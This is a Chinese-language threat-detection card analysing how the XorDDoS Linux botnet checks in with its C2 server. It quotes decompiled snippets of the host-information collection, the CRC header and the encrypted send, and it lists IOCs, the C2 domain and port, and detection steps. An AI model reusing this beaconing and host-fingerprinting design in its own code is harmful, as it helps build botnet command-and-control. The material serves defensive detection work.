---
id: defense-detection-xorddos-online-msg-crc-header-host-info
title: XorDDoS 上线报文与主机信息采集：0x1C CalcHeaderCrc 头 + 0x110 OnLineMsg（uname machine/release、MAGIC_STR、username、version 1.2.3、meminfo/cpuinfo/laninfo、CheckLKM），encrypt_code 后 safesend
type: scenario
domain: defense
path: defense/detection
technique: xorddos-online-msg-crc-header-host-info-upload
tags:
- defense
- detection
- malware
- c2
- protocol
- linux
- traffic-analysis
- threat-hunting
- xorddos
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1447
  verified_at: '2026-12-21T01:22:59+08:00'
  notes: 已对照原文 OnLineMsg 反编译图核对：CalcHeaderCrc 0x1C 头、memset 272/encrypt_code 272/0x110 发送、machine/release/MAGIC_STR/username/1.2.3 字段、GetMemStat/GetCpuinfo/GetLanSpeed/CheckLKM、recv_t 28 与 CRC 校验回包均一致；encrypt_code 算法原文未给出
url: /docs/defense/detection/defense-detection-xorddos-online-msg-crc-header-host-info/
draft: false
kb_aliases:
- XorDDoS 上线报文
- OnLineMsg
- CalcHeaderCrc
- XorDDoS C2 协议
- 0x1C 头 0x110 报文
- XorDDoS 信息收集
- jun6.f3322.net
---

## 一句话结论

XorDDoS 上线时先发 0x1C 字节的 Header（`Header.CRC = CalcHeaderCrc(Header)`），再发 0x110 字节的 `OnLineMsg`：其中填有 `uname()` 的 machine/release（各 65）、`MAGIC_STR`（33）、username、版本串 `"1.2.3"`（6）、`GetMemStat`/`GetCpuinfo`/`GetLanSpeed` 得到的 meminfo/cpuinfo/laninfo 与 `CheckLKM()` 结果，`encrypt_code(&OnLineMsg, 272)` 加密后 `safesend` 发出；收到 28(0x1C) 字节回包先校验 CRC 再 `send_udp(ip_0, port)` 进入指令循环。

## 原理

- **报文顺序**（原文反编译）：
  `Header.CRC = CalcHeaderCrc(Header);`
  `memset(&OnLineMsg, 0, 272); uname(&uts);`
  `memmove(OnLineMsg.machine, uts.machine, 65); memmove(OnLineMsg.release, uts.release, 65);`
  `memmove(OnLineMsg.MAGIC_STR, MAGIC_STR, 33); memmove(OnLineMsg.username, &unk_80B10FB, 3); memmove(OnLineMsg.version, "1.2.3", 6);`
  `GetMemStat(&OnLineMsg.meminfo); GetCpuinfo(OnLineMsg.cpuinfo); v4 = ntohl(self_ip); OnLineMsg.laninfo = GetLanSpeed(v4); OnLineMsg.sys = CheckLKM();`
  `encrypt_code(&OnLineMsg, 272);`
  `safesend(sock_fd, (char *)&Header, 0x1C); safesend(sock_fd, (char *)&OnLineMsg, 0x110);`
- **回包校验与进入指令循环**：`recv_t(sock_fd, &Header, 0x1C, 2) == 28` 后，用 `Header.CRC` 与 `CalcHeaderCrc`（重新代入 `Header.Task_Num`、`Header.BeginIP`）比对，通过则 `sleep(1); send_udp(ip_0, port);`，之后每次 `saferecv_t(sock_fd, &Header, 0x1C, 2)` 读 0x1C 头并同样校验 CRC（`Header.CRC != CalcHeaderCrc(...)` 即 break）。
- **信息采集的目的**：把肉鸡的 CPU、内存、带宽信息上传中控，供其决定后续攻击强度（原文描述）。
- **识别特征**：上行固定 `0x1C + 0x110` 两段、0x1C 头带 CRC、0x110 段经 `encrypt_code` 加密且内含 uname 字段/版本 `1.2.3`；`MAGIC_STR` 与 `CheckLKM` 结果也在报文中。
- **样本信息（原文）**：ELF 32-bit LSB executable（Intel 80386），647.3 KB，原始文件名 `rnpgrcoywx`，MD5 `f46a3392c3887250aeaa7d23d8de704a`，SHA256 `d5e132cdf32bef6bb58dd043a6c4abd25f9addfe2c0c7335fd822e98bfeed1cd`，VT 41/59，C2 `jun6.f3322.net`（端口 9986）。

## 触发条件

- 样本在 Linux 主机运行并连上中控（解析 `jun6.f3322.net` 的 A 记录变化多端，原文列出 118.184.43.*、115.126.104.*、43.230.145.*、115.126.25.*、115.231.218.*、118.193.194.*、27.126.188.* 等）。
- 检测方需能抓到流量或取得样本内存，以比对报文结构与标记串。

## 利用步骤

1. 抓包：找连续的 0x1C + 0x110 两段上行（0x1C 头之后紧跟 0x110 载荷）。
2. 用 `CalcHeaderCrc` 口径校验 0x1C 头（CRC 字段 + Task_Num + BeginIP）。
3. 解密 0x110 段（`encrypt_code`，272 字节），检查 uname 的 machine/release、版本 `"1.2.3"` 等字段。
4. 主机侧可扫内存中的 `"1.2.3"`、`MAGIC_STR` 等标记，以及 `jun6.f3322.net:9986` 的解析记录。

## PoC

无 PoC（原文只给出反编译片段与样本信息，未给出 `encrypt_code` 算法与完整结构体定义）。

## 变体与关联

- 同一样本其它卡：C2 配置串解密 [[code-analysis-reverse-linux-xorddos-remotestr-encrypt-code-c2-decrypt]]、持久化 [[pentest-persistence-linux-xorddos-initd-rcsymlink-chkconfig-cron-hourly]]、rootkit 隐藏 [[pentest-persistence-linux-xorddos-rs-dev-ioctl-hide-pid-port]]。
- 同类 C2 协议识别卡：[[defense-detection-bisonal-http-c2-rc4-beacon-protocol]]。

## 检测与防御

- 检测：流量中 0x1C 头 + 0x110 载荷成对出现、CRC 校验头；IOC：域名 `jun6.f3322.net`、MD5 `f46a3392c3887250aeaa7d23d8de704a`、SHA256 `d5e132cdf32bef6bb58dd043a6c4abd25f9addfe2c0c7335fd822e98bfeed1cd`、样本名 `rnpgrcoywx`。
- 防御：封锁已知 C2 域名与 IP 段；主机侧监控可疑 ELF 的持久化落点；对上线异常外联做告警。
